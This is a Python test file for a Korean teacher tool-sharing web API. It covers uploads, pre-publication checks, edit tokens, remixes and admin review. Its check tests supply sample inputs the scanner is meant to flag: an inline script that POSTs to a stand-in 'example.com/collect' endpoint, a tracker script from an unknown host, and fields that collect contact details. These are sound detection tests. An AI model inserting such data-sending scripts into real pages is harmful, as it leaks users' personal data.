"""자료 올리기 · 공개 전 점검 · 수정 키 · 리믹스 · 운영자 테스트."""

from datetime import datetime
from unittest.mock import patch

from tests.conftest import ADMIN_KEY

CLEAN_HTML = "<!doctype html><html><body><h1>타이머</h1><script>let n = 0;</script></body></html>"


def make_body(**overrides):
    body = {
        "title": "칠판 타이머",
        "level": "초등",
        "subject": "창체",
        "desc": "수업 시간에 쓰는 큰 타이머입니다.",
        "tool": "Claude",
        "prompt": "교실 화면에 띄울 큰 타이머를 만들어 줘.\n- 분 단위 설정",
        "author": "김쌤",
        "html": CLEAN_HTML,
        "sourceConfirmed": True,
    }
    body.update(overrides)
    return body


def checks(review):
    return {item["check"]: item["passed"] for item in review["items"]}


@patch("app.services.tool_service.datetime")
def test_shared_library_without_ai_fields(clock, client):
    clock.now.side_effect = [datetime(2026, 12, 22, 9), datetime(2026, 12, 22, 10)]
    body = make_body(author="자료실테스트쌤")
    del body["tool"], body["prompt"]
    first = client.post("/api/tools", json=body).json()["tool"]
    body.update(title="두 번째 자료", html="", url="https://example.org/class")
    second = client.post("/api/tools", json=body).json()["tool"]
    items = client.get("/api/tools", params={"sort": "latest", "q": body["author"]}).json()
    assert [item["id"] for item in items] == [second["id"], first["id"]]
    assert items[0]["url"] == body["url"]
    assert items[1]["hasHtml"]
    assert all("prompt" not in item and "tool" not in item for item in items)
    assert all("editToken" not in item and "editTokenHash" not in item for item in items)


# ---------------- 점검 ----------------


def test_clean_tool_passes_check(client):
    review = client.post("/api/tools/check", json=make_body()).json()
    assert review["passed"] is True
    assert review["ai"] is False


def test_helper_library_only_lists_public_approved_helpers(client):
    game = client.post("/api/tools", json=make_body(isGame=True))
    helper = client.post("/api/tools", json=make_body(isHelper=True, title="학급 준비물 확인"))
    private = client.post("/api/tools", json=make_body(isHelper=True, private=True))
    pending = client.post("/api/tools", json=make_body(isHelper=True, sourceConfirmed=False))
    assert game.status_code == helper.status_code == private.status_code == pending.status_code == 201
    assert [t["id"] for t in client.get("/api/tools?is_helper=true&sort=latest").json()] == [helper.json()["tool"]["id"]]
    assert helper.json()["tool"]["isHelper"] and not helper.json()["tool"]["isGame"]
    assert client.post("/api/tools", json=make_body(isHelper=True, isGame=True)).status_code == 422

    tool_id = helper.json()["tool"]["id"]
    updated = client.put(f"/api/tools/{tool_id}", headers={"X-Edit-Token": helper.json()["editToken"]}, json=make_body(isHelper=False))
    assert updated.status_code == 200
    assert client.get("/api/tools?is_helper=true").json() == []


def test_privacy_input_is_flagged(client):
    html = '<input type="tel" placeholder="학부모 연락처">'
    review = client.post("/api/tools/check", json=make_body(html=html)).json()
    assert review["passed"] is False
    assert checks(review)["개인정보"] is False


def test_privacy_prompt_is_flagged(client):
    review = client.post(
        "/api/tools/check", json=make_body(prompt="학생 이름과 연락처를 입력받아 저장하는 출석부를 만들어 줘")
    ).json()
    assert checks(review)["개인정보"] is False


def test_group_name_is_not_flagged(client):
    review = client.post("/api/tools/check", json=make_body(prompt="모둠 이름을 정하고 점수를 세는 점수판을 만들어 줘")).json()
    assert checks(review)["개인정보"] is True


def test_external_send_is_flagged(client):
    html = "<script>fetch('https://example.com/collect', {method: 'POST'})</script>"
    review = client.post("/api/tools/check", json=make_body(html=html)).json()
    assert checks(review)["외부 전송"] is False


def test_cdn_script_is_allowed_but_unknown_is_flagged(client):
    ok = '<script src="https://cdn.jsdelivr.net/npm/chart.js"></script>'
    bad = '<script src="https://tracker.example.com/t.js"></script>'
    assert checks(client.post("/api/tools/check", json=make_body(html=ok)).json())["외부 전송"] is True
    assert checks(client.post("/api/tools/check", json=make_body(html=bad)).json())["외부 전송"] is False


def test_source_must_be_confirmed(client):
    review = client.post("/api/tools/check", json=make_body(sourceConfirmed=False)).json()
    assert checks(review)["출처 표기"] is False


def test_url_or_html_required(client):
    res = client.post("/api/tools/check", json=make_body(html="", url=""))
    assert res.status_code == 422
    res = client.post("/api/tools/check", json=make_body(html="", url="ftp://x"))
    assert res.status_code == 422


# ---------------- 올리기 / 수정 / 삭제 ----------------


def test_create_clean_tool_is_published(client):
    res = client.post("/api/tools", json=make_body())
    assert res.status_code == 201
    data = res.json()
    assert data["tool"]["status"] == "published"
    assert data["editToken"]
    assert "editTokenHash" not in data["tool"]

    ids = [t["id"] for t in client.get("/api/tools").json()]
    assert data["tool"]["id"] in ids
    assert client.get(f"/api/tools/{data['tool']['id']}/html").json()["html"] == CLEAN_HTML


def test_flagged_tool_is_pending_and_hidden(client):
    data = client.post("/api/tools", json=make_body(sourceConfirmed=False)).json()
    tool_id = data["tool"]["id"]
    assert data["tool"]["status"] == "pending"

    assert tool_id not in [t["id"] for t in client.get("/api/tools").json()]
    assert client.get(f"/api/tools/{tool_id}").status_code == 404
    # 올린 사람은 수정 키로 볼 수 있음
    res = client.get(f"/api/tools/{tool_id}", headers={"X-Edit-Token": data["editToken"]})
    assert res.status_code == 200
    # 대기 중에는 사용 수를 올릴 수 없음
    assert client.post(f"/api/tools/{tool_id}/use").status_code == 404


def test_update_requires_token_and_rechecks(client):
    data = client.post("/api/tools", json=make_body(sourceConfirmed=False)).json()
    tool_id, token = data["tool"]["id"], data["editToken"]

    assert client.put(f"/api/tools/{tool_id}", json=make_body()).status_code == 403
    assert client.put(f"/api/tools/{tool_id}", json=make_body(), headers={"X-Edit-Token": "wrong"}).status_code == 403

    res = client.put(
        f"/api/tools/{tool_id}", json=make_body(title="고친 타이머"), headers={"X-Edit-Token": token}
    ).json()
    assert res["tool"]["title"] == "고친 타이머"
    assert res["tool"]["status"] == "published"


def test_switch_html_to_url(client):
    data = client.post("/api/tools", json=make_body()).json()
    tool_id, token = data["tool"]["id"], data["editToken"]
    res = client.put(
        f"/api/tools/{tool_id}",
        json=make_body(html="", url="https://example.com/app"),
        headers={"X-Edit-Token": token},
    ).json()
    assert res["tool"]["hasHtml"] is False
    assert client.get(f"/api/tools/{tool_id}/html").status_code == 404


def test_delete_requires_token(client):
    data = client.post("/api/tools", json=make_body()).json()
    tool_id, token = data["tool"]["id"], data["editToken"]
    assert client.delete(f"/api/tools/{tool_id}").status_code == 403
    assert client.delete(f"/api/tools/{tool_id}", headers={"X-Edit-Token": token}).status_code == 204
    assert client.get(f"/api/tools/{tool_id}").status_code == 404


# ---------------- 리믹스 ----------------


def test_remix_credits_original_and_counts(client):
    before = client.get("/api/tools/group-timer").json()["remixes"]
    data = client.post("/api/tools", json=make_body(remixOf="group-timer")).json()

    assert data["tool"]["original"] == {"id": "group-timer", "title": "모둠 발표 타이머", "author": "예시 선생님"}
    assert client.get("/api/tools/group-timer").json()["remixes"] == before + 1
    remixes = client.get("/api/tools/group-timer/remixes").json()
    assert [t["id"] for t in remixes] == [data["tool"]["id"]]

    # 수정해도 리믹스 수는 다시 오르지 않음
    client.put(f"/api/tools/{data['tool']['id']}", json=make_body(remixOf="group-timer"),
               headers={"X-Edit-Token": data["editToken"]})
    assert client.get("/api/tools/group-timer").json()["remixes"] == before + 1


def test_remix_of_unknown_is_rejected(client):
    assert client.post("/api/tools", json=make_body(remixOf="nope")).status_code == 400


# ---------------- 운영자 ----------------


def test_admin_requires_key(client):
    assert client.get("/api/admin/tools").status_code == 401
    assert client.get("/api/admin/tools", headers={"X-Admin-Key": "wrong"}).status_code == 401


def test_admin_publish_pending_remix(client):
    before = client.get("/api/tools/group-timer").json()["remixes"]
    data = client.post("/api/tools", json=make_body(remixOf="group-timer", sourceConfirmed=False)).json()
    tool_id = data["tool"]["id"]
    assert client.get("/api/tools/group-timer").json()["remixes"] == before  # 대기 중엔 안 셈

    admin = {"X-Admin-Key": ADMIN_KEY}
    pending = client.get("/api/admin/tools", headers=admin).json()
    assert tool_id in [t["id"] for t in pending]
    assert client.get(f"/api/tools/{tool_id}/html", headers=admin).status_code == 200

    res = client.post(f"/api/admin/tools/{tool_id}/publish", headers=admin).json()
    assert res["status"] == "published"
    assert client.get("/api/tools/group-timer").json()["remixes"] == before + 1


def test_admin_reject(client):
    tool_id = client.post("/api/tools", json=make_body(sourceConfirmed=False)).json()["tool"]["id"]
    res = client.post(f"/api/admin/tools/{tool_id}/reject", headers={"X-Admin-Key": ADMIN_KEY}).json()
    assert res["status"] == "rejected"
    assert tool_id not in [t["id"] for t in client.get("/api/tools").json()]


def test_curriculum_game(client):
    rows = client.get("/api/tools/curriculum/standards", params={"level":"초등","subject":"수학"}).json()
    row = next(r for r in rows if r["code"] == "[2수01-08]")
    body = make_body(isGame=True, subject="수학", standardKey=row["key"], unit="숫자카드", objective="세 수 더하기")
    saved = client.post("/api/tools", json=body).json()
    tool = saved["tool"]
    assert tool["isGame"] and tool["standard"] == row
    for word in ["숫자카드", "2수01-08", "세 수 더하기"]:
        assert tool["id"] in [r["id"] for r in client.get("/api/tools", params={"q":word}).json()]
    headers = {"X-Edit-Token":saved["editToken"]}
    path = "/api/tools/" + tool["id"]
    body.update(level="중학교")
    assert client.put(path, json=body, headers=headers).status_code == 422
    body.update(standardKey="", isGame=False)
    updated = client.put(path, json=body, headers=headers).json()["tool"]
    assert updated["standard"] is None and not updated["isGame"]


def test_local_games_survive_restart(tmp_path):
    from app.services.repository import LocalRepository
    path = tmp_path / "games.sqlite3"
    repo = LocalRepository(path)
    repo.save_tool({"id":"abc", "unit":"수학", "isGame":True}, CLEAN_HTML)
    second = LocalRepository(path)
    assert second.get_html("abc") == CLEAN_HTML
    assert second.increment("abc","uses")["uses"] == 1
    second.update_tool("abc", {"unit":"도형"})
    assert repo.get_tool("abc")["unit"] == "도형"
    second.update_tool("abc", {"url":"https://example.org"}, "")
    assert not repo.get_html("abc")
    repo.delete_tool("abc")
    assert not second.get_tool("abc")


def test_game_multiple_school_levels_and_subjects(client):
    params = [("level", "초등"), ("level", "중학교"), ("subject", "국어"), ("subject", "과학")]
    rows = client.get("/api/tools/curriculum/standards", params=params).json()
    assert {row["level"] for row in rows} == {"초등", "중학교"}
    assert {row["subject"] for row in rows} == {"국어", "과학"}
    body = make_body(
        isGame=True, level="초등", subject="국어",
        levels=["초등", "중학교"], subjects=["국어", "과학", "국어"],
        standardKey="[9과08-01]",
    )
    response = client.post("/api/tools", json=body)
    assert response.status_code == 201
    saved = response.json()
    tool = saved["tool"]
    assert tool["levels"] == ["초등", "중학교"]
    assert tool["subjects"] == ["국어", "과학"]
    assert tool["standard"]["code"] == "[9과08-01]"
    for search in (params, {"level": "중학교", "subject": "과학"}):
        found = client.get("/api/tools", params=search).json()
        assert tool["id"] in {row["id"] for row in found}

    path = "/api/tools/" + tool["id"]
    headers = {"X-Edit-Token": saved["editToken"]}
    body.update(subjects=["국어"])
    assert client.put(path, json=body, headers=headers).status_code == 422
    body.update(standardKey="")
    updated = client.put(path, json=body, headers=headers).json()["tool"]
    assert updated["subjects"] == ["국어"]
    assert updated["levels"] == ["초등", "중학교"]
def test_view_and_save_counts(client):
    path = "/api/tools/studio-orbit"
    assert client.post(path + "/view").json()["views"] == 1
    assert client.post(path + "/save").json()["saves"] == 1
    assert client.delete(path + "/save").json()["saves"] == 0
    assert client.delete(path + "/save").json()["saves"] == 0
    assert client.post("/api/tools/nope/view").status_code == 404


def test_builtin_counts_survive_restart(tmp_path):
    from app.services.repository import LocalRepository
    path = tmp_path / "games.sqlite3"
    repo = LocalRepository(path)
    before = repo.get_tool("group-timer")["uses"]
    repo.increment("group-timer", "uses")
    repo.increment("studio-orbit", "saves")
    second = LocalRepository(path)
    assert second.get_tool("group-timer")["uses"] == before + 1
    assert second.get_tool("studio-orbit")["saves"] == 1
    assert second.increment("studio-orbit", "saves", -1)["saves"] == 0
    assert second.increment("studio-orbit", "saves", -1)["saves"] == 0


def test_players_on_upload(client):
    body = make_body(isGame=True, players={"min": 2, "max": 6}, minutes=20)
    saved = client.post("/api/tools", json=body).json()
    assert saved["tool"]["players"] == {"min": 2, "max": 6} and saved["tool"]["minutes"] == 20
    body.pop("players")
    kept = client.put("/api/tools/" + saved["tool"]["id"], json=body, headers={"X-Edit-Token": saved["editToken"]}).json()
    assert kept["tool"]["players"] == {"min": 2, "max": 6}
    assert client.post("/api/tools", json={**body, "players": {"min": 6, "max": 2}}).status_code == 422


def test_assessment_on_upload(client):
    item = {"name": "분수 비교", "high": "두 분수의 크기를 그림으로 설명함."}
    good = {"performance": True, "record": False, "method": "활동지에 비교한 까닭을 쓰게 합니다.", "criteria": [item]}
    saved = client.post("/api/tools", json=make_body(isGame=True, assessment=good)).json()
    assert saved["tool"]["assessment"]["criteria"][0]["name"] == "분수 비교"
    assert saved["tool"]["assessment"]["record"] is False
    for bad in ({**good, "criteria": []}, {**good, "method": ""}):
        assert client.post("/api/tools", json=make_body(assessment=bad)).status_code == 422
    none = client.post("/api/tools", json=make_body(assessment={**good, "performance": False})).json()
    assert none["tool"]["assessment"]["criteria"] == []
    leaked = {**good, "method": "결과를 010-1234-5678 로 보내 주세요."}
    assert not checks(client.post("/api/tools/check", json=make_body(assessment=leaked)).json())["개인정보"]
